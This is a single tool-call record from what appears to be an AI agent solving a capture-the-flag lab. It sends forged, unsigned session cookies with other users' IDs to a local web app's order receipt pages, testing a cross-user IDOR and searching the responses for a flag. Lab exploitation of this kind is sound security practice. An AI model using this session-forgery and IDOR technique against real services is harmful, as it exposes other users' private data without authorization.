# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 使用伪造的无签名session访问已知有效order_id验证跨用户IDOR并提取flag","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"H":["Cookie: session=eyJ1c2VyX2lkIjoxMDAzMX0.","Cookie: session=eyJ1c2VyX2lkIjoxMDAzM30.","Cookie: session=eyJ1c2VyX2lkIjoxMDAzMH0.","Cookie: session=eyJ1c2VyX2lkIjoxMDAzNH0."],"base-url":"http://127.0.0.1:32844","concurrent":5,"keyword":"flag","max-body-size":8192,"method":"GET","paths":"/order/300123/receipt\n/order/300214/receipt\n/order/300327/receipt\n/order/300481/receipt","redirect-times":0,"timeout":10},"identifier":"forge_session_cross_user_idor","next_movements":[{"id":"jwt_forge_cross_user","op":"done"}]}
```

